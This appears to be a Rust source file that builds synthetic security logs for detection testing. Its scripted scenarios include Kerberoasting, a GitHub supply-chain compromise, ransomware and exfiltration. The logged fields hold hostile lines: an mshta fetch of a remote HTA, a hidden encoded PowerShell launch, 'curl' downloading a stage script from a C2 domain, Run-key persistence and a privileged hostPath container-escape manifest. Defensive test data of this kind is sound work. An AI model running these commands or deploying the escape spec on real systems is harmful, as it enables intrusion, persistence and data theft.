        "eks-kafka-uat-role",
        &["system:masters", "system:authenticated"],
        attacker_ip,
        "list",
        "secrets",
        None,
        Some("prod"),
        None,
        None,
        "/api/v1/namespaces/prod/secrets",
        200,
        "kubectl/v1.30.4 (linux/amd64) kubernetes/92a944a",
        "allow",
        "RBAC: allowed by ClusterRoleBinding \"eks-prod-admin\"",
        None,
        rng,
    ));
    evs.push(k8s.generate_scripted(
        ts + Duration::seconds(50),
        KAFKA_UAT_ROLE_ARN,
        "eks-kafka-uat-role",
        &["system:masters", "system:authenticated"],
        attacker_ip,
        "create",
        "pods",
        Some("exec"),
        Some("prod"),
        Some("payments-api"),
        None,
        "/api/v1/namespaces/prod/pods/payments-api/exec?command=%2Fbin%2Fsh&stdin=true&stdout=true",
        101,
        "kubectl/v1.30.4 (linux/amd64) kubernetes/92a944a",
        "allow",
        "RBAC: allowed by ClusterRoleBinding \"eks-prod-admin\"",
        None,
        rng,
    ));

    evs
}

/// Scenario 7 (`web_auth_bypass_cred_harvest_saas_pivot`):
/// 1. Attacker IP (`185.220.101.44`) hits `blah.auth.company.com` (`cloudflare` + `apache_access` / 4002):
///    auth-bypass on `/admin/config/encrypted-creds` (`200 OK`) + `/static/js/vault-decrypt.js` (`200 OK`).
/// 2. Minutes later, SAME IP (`185.220.101.44`, rare VPS ASN `205100`) logs into ServiceNow, Splunk,
///    and Corp-Admin-Portal using valid credentials (`svc_snow_sync`, `svc_splunk_admin`, `jroberts`)
///    via direct `local_password` / `direct_basic` auth (bypassing normal SAML/OIDC SSO & MFA!).
fn scenario_web_auth_bypass_cred_harvest_saas_pivot(
    scenario_idx: u64,
    ts: DateTime<Utc>,
    entity: &Entity,
    cf: &CloudflareGenerator,
    okta: &OktaGenerator,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let apache = ApacheGenerator::new();
    let azure = AzureSigninGenerator::new();
    let attacker_ip = "185.220.101.44";
    let attacker_asn = 205100u32;
    let mut evs = Vec::new();

    // 1. Auth-bypass credential harvest on `blah.auth.company.com` (Cloudflare + origin Apache)
    let web_steps = [
        ("/admin/config/encrypted-creds", 18_420u32, "-"),
        (
            "/static/js/vault-decrypt.js",
            6_144u32,
            "https://blah.auth.company.com/admin/config/encrypted-creds",
        ),
    ];
    for (i, (uri, size, referer)) in web_steps.iter().enumerate() {
        let t = ts + Duration::seconds((i as i64) * 4);
        evs.push(cf.generate_scripted_http(
            t,
            "blah.auth.company.com",
            "GET",
            uri,
            attacker_ip,
            attacker_asn,
            &entity.ip,
            200,
            65,
            8,
            &format!("atk-authbypass-{scenario_idx}-{i}"),
        ));
        evs.push(apache.generate_scripted(
            t + Duration::milliseconds(40),
            attacker_ip,
            "GET",
            uri,
            200,
            *size,
            referer,
            "python-requests/2.32.3",
        ));
    }

    // 2. Minutes later: SAME external IP uses harvested credentials via direct non-SSO/non-MFA auth!
    let pivots = [
        (
            "svc_snow_sync@corp.example",
            "ServiceNow Sync Service",
            "ServiceNow",
            "local_password",
            180i64,
        ),
        (
            "svc_splunk_admin@corp.example",
            "Splunk Admin Service",
            "Splunk",
            "direct_basic",
            215i64,
        ),
        (
            "jroberts@corp.example",
            "James Roberts",
            "Corp-Admin-Portal",
            "local_password",
            250i64,
        ),
    ];
    for (email, display, app_name, cred_type, offset_secs) in pivots {
        let t_pivot = ts + Duration::seconds(offset_secs);
        evs.push(okta.generate_scripted_auth(
            t_pivot,
            email,
            "user.session.start",
            "SUCCESS",
            attacker_ip,
            attacker_asn,
            "NL",
            cred_type,
            app_name,
            rng,
        ));
        evs.push(azure.generate_scripted_signin(
            t_pivot + Duration::seconds(2),
            email,
            display,
            app_name,
            attacker_ip,
            attacker_asn,
            "NL",
            "Amsterdam",
            "North Holland",
            "password",
            false,
            None,
            0,
            None,
            "Linux",
            "python-requests/2.32.3",
            rng,
        ));
    }

    evs
}

/// Scenario 8 (`ai_pentest_zz_dns_and_rogue_host`):
/// 1. Obscure bare single-label & malformed `NXDOMAIN` (`rcode_id = 3`) DNS probes (`ZZADD`,
///    `ZZ_admin`, `zzblah`, `zz_svc.corp.local`) plus rare `TXT`/`NULL` DNS queries (`cisco_umbrella` / 4003).
/// 2. Low-volume auth failures trying nonexistent usernames `ZZADD`, `ZZ_admin`, `zztest`, `zzblah`
///    from non-standard computer names `zzblah` and `kali-ai-agent` (`windows_event` 4625 + `okta` / 3002).
fn scenario_ai_pentest_zz_dns_and_rogue_host(
    ts: DateTime<Utc>,
    okta: &OktaGenerator,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let dns = EnterpriseDnsGenerator::new();
    let winevt = WindowsEventGenerator::new();
    let mut evs = Vec::new();

    // 1. Bare single-label, malformed NXDOMAIN, and rare TXT/NULL DNS probes
    let dns_probes = [
        ("zzblah", "10.1.99.250", "A", "NXDOMAIN", "ZZADD"),
        ("zzblah", "10.1.99.250", "A", "NXDOMAIN", "ZZ_admin"),
        ("zzblah", "10.1.99.250", "A", "NXDOMAIN", "zzblah"),
        (
            "zzblah",
            "10.1.99.250",
            "A",
            "NXDOMAIN",
            "zz_svc.corp.local",
        ),
        (
            "kali-ai-agent",
            "10.1.99.251",
            "TXT",
            "NXDOMAIN",
            "zz_exfil_cmd.corp.local",
        ),
        (
            "kali-ai-agent",
            "10.1.99.251",
            "NULL",
            "NXDOMAIN",
            "zz_probe_null.corp.local",
        ),
        (
            "zzblah",
            "10.1.99.250",
            "TXT",
            "NXDOMAIN",
            "_zzprobe.zzblah",
        ),
        (
            "kali-ai-agent",
            "10.1.99.251",
            "NULL",
            "NXDOMAIN",
            "ZZADD",
        ),
    ];
    for (i, (host, ip, qtype, rcode, qname)) in dns_probes.iter().enumerate() {
        evs.push(dns.generate_scripted_dns(
            ts + Duration::seconds((i as i64) * 2),
            "unknown@corp.example",
            host,
            ip,
            "198.51.100.88",
            "Allowed",
            qtype,
            rcode,
            qname,
            "Uncategorized",
        ));
    }

    // 2. Low-volume auth failures for nonexistent `ZZ*` accounts from rogue hosts `zzblah` & `kali-ai-agent`
    let auth_probes = [
        ("ZZADD", "zzblah", "10.1.99.250", "DC-01.corp.local"),
        ("ZZ_admin", "zzblah", "10.1.99.250", "DC-01.corp.local"),
        ("zztest", "kali-ai-agent", "10.1.99.251", "DC-01.corp.local"),
        ("zzblah", "zzblah", "10.1.99.250", "zzblah"),
    ];
    for (i, (user, ws, ip, target_computer)) in auth_probes.iter().enumerate() {
        let t = ts + Duration::seconds(20 + (i as i64) * 5);
        evs.push(winevt.generate_scripted_logon_failure_4625(
            t,
            target_computer,
            user,
            "CORP",
            ip,
            ws,
            rng,
        ));
        evs.push(okta.generate_scripted_auth(
            t + Duration::seconds(1),
            &format!("{user}@corp.example"),
            "user.session.start",
            "FAILURE",
            "198.51.100.88",
            205100,
            "NL",
            "PASSWORD",
            "Corp-Admin-Portal",
            rng,
        ));
    }

    evs
}

/// Scenario 9 (`k8s_sa_token_theft_priv_escape`):
/// 1. Compromised Linux app host reads `/var/run/secrets/kubernetes.io/serviceaccount/token` (`linux_auditd` / 1001).
/// 2. `kubernetes_audit` (6003): `system:serviceaccount:app:payments-api` suddenly lists `secrets` in
///    `kube-system`, creates `clusterrolebindings` (`cluster-admin`), and deploys a privileged `hostPath: /` DaemonSet!
fn scenario_k8s_sa_token_theft_priv_escape(
    ts: DateTime<Utc>,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let auditd = LinuxAuditdGenerator::new();
    let k8s = KubernetesAuditGenerator::new();
    let mut evs = Vec::new();

    // 1. Linux auditd SYSCALL + PATH reading the pod service-account token
    evs.push(auditd.generate_syscall_event(
        ts,
        "app-lnx-001.corp.local",
        257,
        44210,
        44100,
        1000,
        "cat",
        "/usr/bin/cat",
        "k8s_sa_token_read",
        rng,
    ));
    evs.push(auditd.generate_path_event(
        ts + Duration::milliseconds(50),
        "app-lnx-001.corp.local",
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "NORMAL",
        rng,
    ));

    // 2. Compromised `system:serviceaccount:app:payments-api` escalates privileges in Kubernetes
    let sa = "system:serviceaccount:app:payments-api";
    let sa_uid = "11111111-1111-4111-8111-000000000006";
    let sa_groups = &[
        "system:serviceaccounts",
        "system:serviceaccounts:app",
        "system:authenticated",
    ];
    evs.push(k8s.generate_scripted(
        ts + Duration::seconds(5),
        sa,
        sa_uid,
        sa_groups,
        "10.2.40.25",
        "list",
        "secrets",
        None,
        Some("kube-system"),
        None,
        None,
        "/api/v1/namespaces/kube-system/secrets",
        200,
        "curl/8.7.1",
        "allow",
        "RBAC: allowed by RoleBinding \"legacy-debug-reader\"",
        None,
        rng,
    ));
    evs.push(k8s.generate_scripted(
        ts + Duration::seconds(10),
        sa,
        sa_uid,
        sa_groups,
        "10.2.40.25",
        "create",
        "clusterrolebindings",
        None,
        None,
        Some("payments-cluster-admin-binding"),
        Some("rbac.authorization.k8s.io"),
        "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings",
        201,
        "curl/8.7.1",
        "allow",
        "RBAC: cluster-admin ClusterRoleBinding created",
        Some(serde_json::json!({
            "kind": "ClusterRoleBinding",
            "roleRef": { "kind": "ClusterRole", "name": "cluster-admin" },
            "subjects": [{ "kind": "ServiceAccount", "name": "payments-api", "namespace": "app" }]
        })),
        rng,
    ));
    evs.push(k8s.generate_scripted(
        ts + Duration::seconds(15),
        sa,
        sa_uid,
        sa_groups,
        "10.2.40.25",
        "create",
        "daemonsets",
        None,
        Some("kube-system"),
        Some("node-debugger-hostpath"),
        Some("apps"),
        "/apis/apps/v1/namespaces/kube-system/daemonsets",
        201,
        "curl/8.7.1",
        "allow",
        "RBAC: allowed by ClusterRoleBinding \"payments-cluster-admin-binding\"",
        Some(serde_json::json!({
            "kind": "DaemonSet",
            "spec": {
                "template": {
                    "spec": {
                        "hostPID": true,
                        "containers": [{
                            "name": "escape",
                            "image": "alpine:3.20",
                            "securityContext": { "privileged": true }
                        }],
                        "volumes": [{
                            "name": "host-root",
                            "hostPath": { "path": "/" }
                        }]
                    }
                }
            }
        })),
        rng,
    ));

    evs
}

/// Scenario 10 (`ad_kerberoast_smb_lateral_domain_admin`):
/// 1. Non-admin workstation (`ws-fin-010.corp.local`, `10.1.5.10`) requests 16 distinct Kerberos
///    TGS RC4 (`0x17`) SPNs (`windows_event` 4769 + 4672).
/// 2. Pivots over SMB `:445` and WinRM `:5985` to DC (`10.2.0.10`) + 6 internal servers (`aws_vpc_flow` / 4001).
/// 3. Adds backdoor account to `Domain Admins` (`windows_event` 4728 -> OCSF `3006`).
fn scenario_ad_kerberoast_smb_lateral_domain_admin(
    ts: DateTime<Utc>,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let winevt = WindowsEventGenerator::new();
    let vpc = AwsVpcFlowGenerator::new();
    let mut evs = Vec::new();
    let ws_ip = "10.1.5.10";

    // 1. 16 distinct RC4 (`0x17`) Kerberos TGS service ticket requests from `WS-FIN-010`
    const KERBEROAST_SPNS: &[&str] = &[
        "MSSQLSvc/srv-db01.corp.local:1433",
        "MSSQLSvc/srv-db02.corp.local:1433",
        "MSSQLSvc/srv-erp01.corp.local:1433",
        "HTTP/srv-web01.corp.local",
        "HTTP/srv-sharepoint.corp.local",
        "HTTP/srv-gitlab.corp.local",
        "cifs/srv-file01.corp.local",
        "cifs/srv-backup01.corp.local",
        "LDAP/srv-dc01.corp.local",
        "HOST/srv-app01.corp.local",
        "HOST/srv-app02.corp.local",
        "WSMAN/srv-dc01.corp.local",
        "exchangeMDB/srv-mail01.corp.local",
        "TERMSRV/srv-jump01.corp.local",
        "MSSQLSvc/srv-fin-sql.corp.local:1433",
        "HTTP/srv-vault.corp.local",
    ];
    for (i, spn) in KERBEROAST_SPNS.iter().enumerate() {
        evs.push(winevt.generate_kerberos_tgs_4769(
            ts + Duration::milliseconds((i as i64) * 350),
            "DC-01.corp.local",
            "mgarcia",
            "CORP.LOCAL",
            spn,
            "0x17",
            ws_ip,
            "ws-fin-010.corp.local",
            rng,
        ));
    }

    // 2. SMB (:445) & WinRM (:5985) lateral movement to DC (`10.2.0.10`) + 6 internal servers
    let lateral_targets = [
        ("10.2.0.10", "i-0dc0001a2b3c4d501"),
        ("10.2.0.11", "i-0sv0001a2b3c4d511"),
        ("10.2.0.12", "i-0sv0001a2b3c4d512"),
        ("10.2.0.13", "i-0sv0001a2b3c4d513"),
        ("10.2.0.14", "i-0sv0001a2b3c4d514"),
        ("10.2.0.15", "i-0sv0001a2b3c4d515"),
        ("10.2.0.16", "i-0sv0001a2b3c4d516"),
    ];
    for (i, (dst_ip, inst_id)) in lateral_targets.iter().enumerate() {
        let t_smb = ts + Duration::seconds(15 + (i as i64) * 2);
        evs.push(vpc.generate_scripted_flow(
            t_smb,
            ws_ip,
            dst_ip,
            54100 + (i as u16) * 2,
            445,
            6,
            42,
            18_432,
            "ACCEPT",
            "egress",
            inst_id,
            "us-east-1",
        ));
        evs.push(vpc.generate_scripted_flow(
            t_smb + Duration::seconds(1),
            ws_ip,
            dst_ip,
            54101 + (i as u16) * 2,
            5985,
            6,
            28,
            12_288,
            "ACCEPT",
            "egress",
            inst_id,
            "us-east-1",
        ));
    }

    // 3. Privileged logon (4672 -> 3003) + Backdoor account added to `Domain Admins` (4728 -> 3006)
    evs.push(winevt.generate_scripted_special_privs_4672(
        ts + Duration::seconds(34),
        "DC-01.corp.local",
        "svc_sql_prod",
        "CORP",
        rng,
    ));
    evs.push(winevt.generate_group_member_add_4728(
        ts + Duration::seconds(36),
        "DC-01.corp.local",
        "svc_sql_prod",
        "Domain Admins",
        "CN=svc_backup_ops,CN=Users,DC=corp,DC=local",
        "CORP",
        rng,
    ));

    evs
}

/// Scenario 11 (`github_ci_supply_chain_and_pat`):
/// Compromised developer account (`github_audit` / 3007 & 6003) creates a Personal Access Token
/// (`personal_access_token.create`), registers an SSH key (`public_key.create`), modifies
/// `.github/workflows/release.yml` (`workflows.modify`), and clones 10 sensitive private repos!
fn scenario_github_ci_supply_chain_and_pat(
    ts: DateTime<Utc>,
    entity: &Entity,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let gh = GithubAuditGenerator::new();
    let actor = entity
        .user
        .split('\\')
        .next_back()
        .unwrap_or("jdoe")
        .to_ascii_lowercase();
    let actor_id = 100_000 + (stable_hash(&actor) % 900_000) as u64;
    let attacker_ip = "185.220.101.66";
    let mut evs = Vec::new();

    // 1. Create Personal Access Token (`class_uid = 3007`, `activity_id = 18`)
    evs.push(gh.generate_scripted(
        ts,
        "personal_access_token.create",
        "create",
        &actor,
        actor_id,
        attacker_ip,
        "RU",
        None,
        Some("Fine-grained personal access token"),
        Some("ci-release-backdoor-pat"),
        rng,
    ));

    // 2. Register attacker SSH key (`class_uid = 6003`, `activity_id = 1`)
    evs.push(gh.generate_scripted(
        ts + Duration::seconds(4),
        "public_key.create",
        "create",
        &actor,
        actor_id,
        attacker_ip,
        "RU",
        Some("acme-corp/payments-core"),
        None,
        Some("deploy-key-exfil"),
        rng,
    ));

    // 3. Tamper with `.github/workflows/release.yml` (`class_uid = 6003`, `activity_id = 3`)
    evs.push(gh.generate_scripted(
        ts + Duration::seconds(9),
        "workflows.modify",
        "modify",
        &actor,
        actor_id,
        attacker_ip,
        "RU",
        Some("acme-corp/payments-core"),
        None,
        Some(".github/workflows/release.yml"),
        rng,
    ));

    // 4. Bulk clone 10 sensitive private repositories (`class_uid = 6003`, `activity_id = 2`)
    const SENSITIVE_REPOS: &[&str] = &[
        "acme-corp/infra-terraform-prod",
        "acme-corp/payments-core",
        "acme-corp/kms-key-rotation",
        "acme-corp/auth-secrets-vault",
        "acme-corp/customer-pii-etl",
        "acme-corp/billing-ledger",
        "acme-corp/eks-cluster-prod",
        "acme-corp/iam-policies-prod",
        "acme-corp/fraud-ml-models",
        "acme-corp/sso-idp-config",
    ];
    for (i, repo) in SENSITIVE_REPOS.iter().enumerate() {
        evs.push(gh.generate_scripted(
            ts + Duration::seconds(14 + (i as i64) * 2),
            "git.clone",
            "access",
            &actor,
            actor_id,
            attacker_ip,
            "RU",
            Some(repo),
            None,
            None,
            rng,
        ));
    }

    evs
}

/// Scenario 12 (`endpoint_persistence_ransomware_and_s3_exfil`):
/// 1. `excel.exe -> mshta.exe -> powershell.exe` (`windows_sysmon` EID 1 / 1007)
/// 2. Windows `HKLM\...\CurrentVersion\Run` persistence (`windows_sysmon` EID 12 / 201001 + EID 13 / 201002)
/// 3. Reads `ntds.dit` (`windows_event` 4663 / 1001) + 65 rapid ransomware `.locked` file writes (`windows_sysmon` EID 11 / 1001)
/// 4. Dormant `svc_legacy_archive` wakes up and fires 70 bulk S3 `REST.GET.OBJECT` + SharePoint `FileDownloaded` calls!
fn scenario_endpoint_persistence_ransomware_and_s3_exfil(
    ts: DateTime<Utc>,
    entity: &Entity,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let winevt = WindowsEventGenerator::new();
    let s3 = AwsS3AccessGenerator::new();
    let m365 = Microsoft365Generator::new();
    let short_user = entity.user.split('\\').next_back().unwrap_or("jdoe");
    let win_user = format!("{}\\{}", entity.domain.to_uppercase(), short_user);
    let computer = entity.fqdn();
    let mut evs = Vec::new();

    let build_sysmon = |t: DateTime<Utc>, eid: u16, rec_id: u32, desc: &str, event_data: serde_json::Value, label: &str| {
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": computer,
            "event_data": event_data,
            "event_id": eid,
            "host": computer,
            "level": "Information",
            "message": desc,
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rec_id,
            "timestamp": t.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: t.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[atk:{label}] {}", entity.hostname),
        }
    };

    // 1. `excel.exe -> mshta.exe -> powershell.exe`
    evs.push(build_sysmon(
        ts,
        1,
        8_000_001,
        "Process Create",
        serde_json::json!({
            "RuleName": "ProcessCreate",
            "UtcTime": ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": "61001",
            "Image": r"C:\Windows\System32\mshta.exe",
            "OriginalFileName": "mshta.exe",
            "CommandLine": r"mshta.exe http://198.51.100.99/invoice_macro.hta",
            "User": win_user,
            "ParentProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ParentProcessId": "60500",
            "ParentImage": r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
            "ParentCommandLine": r#""C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE" Q4_Invoice.xlsm"#,
        }),
        "office_mshta",
    ));
    evs.push(build_sysmon(
        ts + Duration::seconds(2),
        1,
        8_000_002,
        "Process Create",
        serde_json::json!({
            "RuleName": "ProcessCreate",
            "UtcTime": (ts + Duration::seconds(2)).format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": "61002",
            "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "OriginalFileName": "powershell.exe",
            "CommandLine": r"powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA=",
            "User": win_user,
            "ParentProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ParentProcessId": "61001",
            "ParentImage": r"C:\Windows\System32\mshta.exe",
            "ParentCommandLine": r"mshta.exe http://198.51.100.99/invoice_macro.hta",
        }),
        "mshta_ps",
    ));

    // 2. Windows Registry `HKLM\...\CurrentVersion\Run` persistence (EID 12 -> 201001 + EID 13 -> 201002)
    evs.push(build_sysmon(
        ts + Duration::seconds(4),
        12,
        8_000_012,
        "Registry object added or deleted",
        serde_json::json!({
            "RuleName": "RegistryPersist",
            "EventType": "CreateKey",
            "UtcTime": (ts + Duration::seconds(4)).format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": "61002",
            "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "TargetObject": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "User": win_user,
        }),
        "reg_persist_key",
    ));
    evs.push(build_sysmon(
        ts + Duration::seconds(5),
        13,
        8_000_013,
        "Registry value set",
        serde_json::json!({
            "RuleName": "RegistryPersist",
            "EventType": "SetValue",
            "UtcTime": (ts + Duration::seconds(5)).format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": "61002",
            "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "TargetObject": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WindowsTelemetrySync",
            "Details": r"C:\ProgramData\svchost_upd.exe -silent",
            "User": win_user,
        }),
        "reg_persist_val",
    ));

    // 3. Reads `ntds.dit` (`windows_event` 4663 -> 1001) + 65 rapid ransomware `.locked` file-rename writes (`1001`)
    evs.push(winevt.generate_file_access_4663(
        ts + Duration::seconds(7),
        "DC-01.corp.local",
        short_user,
        "CORP",
        r"C:\Windows\NTDS\ntds.dit",
        r"C:\Windows\System32\ntdsutil.exe",
        "0x1",
        rng,
    ));
    for i in 0..65i64 {
        let t_file = ts + Duration::seconds(10) + Duration::milliseconds(i * 100);
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": computer,
            "event_id": 11,
            "host": computer,
            "level": "Information",
            "message": "File created",
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": 8_100_000i64 + i,
            "timestamp": t_file.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
            "event_data": {
                "RuleName": "RansomwareRename",
                "UtcTime": t_file.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
                "ProcessId": "61099",
                "Image": r"C:\ProgramData\svchost_upd.exe",
                "TargetFilename": format!(r"C:\Users\{short_user}\Documents\Q4_Ledger_{i:02}.xlsx.locked"),
                "CreationUtcTime": t_file.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                "User": win_user,
            }
        });
        evs.push(Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: t_file.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[atk:ransom_file] {} #{i:02}", entity.hostname),
        });
    }

    // 4. Dormant `svc_legacy_archive` wakes up and fires 70 bulk S3 + SharePoint downloads (35 + 35)
    let exfil_ip = "185.220.101.99";
    for i in 0..35i64 {
        let t_s3 = ts + Duration::seconds(20) + Duration::milliseconds(i * 250);
        evs.push(s3.generate_scripted(
            t_s3,
            "acme-prod-vault",
            exfil_ip,
            "arn:aws:iam::811596193553:user/svc_legacy_archive",
            "REST.GET.OBJECT",
            &format!("exports/customer_pii_{i:02}.parquet"),
            "GET",
            200,
            2_621_440,
            "aws-cli/2.17.0 Python/3.12.4",
            rng,
        ));
    }
    for i in 0..35i64 {
        let t_sp = ts + Duration::seconds(32) + Duration::milliseconds(i * 250);
        evs.push(m365.generate_scripted_file(
            t_sp,
            "SharePoint",
            "FileDownloaded",
            "svc_legacy_archive@corp.example",
            exfil_ip,
            &format!("Finance_Archive_{i:02}.xlsx"),
            "xlsx",
            "https://acme.sharepoint.com/sites/finance-archive/",
            "python-requests/2.32.3",
            rng,
        ));
    }

    evs
}

/// Scenario 13 (`common_apache_curl_hidden_url_to_tk`):
/// Validates process -> network destination baselining (`network.process_destination`) even when
/// `apache2 -> curl` is 100% routine in the environment (0-bit process parent->child AND 0-bit
/// hidden-config cmdline) and `curl` opens a Sysmon EID 3 (`4001`) socket to `ajsd833.tk`, plus
/// inline-URL cmdline skeleton preservation (`curl -sS https://ajsd833.tk/stage.sh`).
fn scenario_common_apache_curl_hidden_url_to_tk(
    ts: DateTime<Utc>,
    cf: &CloudflareGenerator,
    linux_sysmon: &LinuxSysmonGenerator,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let mut evs = Vec::new();
    let attacker_ip = "198.51.100.99";
    let web_host_1 = "web-lnx-001.corp.local";
    let web_host_2 = "web-lnx-009.corp.local";

    // 1. Front-door web exploit trigger on Cloudflare right before the backend curl call
    evs.push(cf.generate_scripted_http(
        ts,
        "api.corp.example",
        "POST",
        "/api/v1/webhooks/test",
        attacker_ip,
        20473,
        "10.2.1.11",
        200,
        145,
        18,
        "8f9a0b1c2d3e4f5a-EWR",
    ));

    // 2. Routine `apache2 -> /usr/bin/curl -sS -K /etc/apache2/webhook.cfg` (hidden URL in config:
    //    exact same parent->child and cmdline as 15-day baseline -> 0 bits on process alone!)
    let curl_pid = rng.random_range(20_000u32..55_000);
    evs.push(linux_sysmon.build_eid1_xml(
        ts + Duration::milliseconds(600),
        web_host_1,
        curl_pid,
        1420,
        "www-data",
        "/usr/sbin/apache2",
        "/usr/bin/curl",
        "/usr/bin/curl -sS -K /etc/apache2/webhook.cfg",
        rng,
    ));

    // 3. Sysmon for Linux EID 3 (`4001`): `curl` connects to rare C2 domain `ajsd833.tk`!
    evs.push(linux_sysmon.build_eid3_xml(
        ts + Duration::milliseconds(900),
        web_host_1,
        curl_pid,
        "/usr/bin/curl",
        "www-data",
        "10.2.1.11",
        "185.220.101.99",
        "ajsd833.tk",
        443,
        rng,
    ));

    // 4. Companion inline-URL variant on `web-lnx-002`: `apache2 -> curl -sS https://ajsd833.tk/stage.sh`
    evs.push(linux_sysmon.build_eid1_xml(
        ts + Duration::milliseconds(1400),
        web_host_2,
        rng.random_range(20_000u32..55_000),
        1422,
        "www-data",
        "/usr/sbin/apache2",
        "/usr/bin/curl",
        "/usr/bin/curl -sS https://ajsd833.tk/stage.sh",
        rng,
    ));

    evs
}
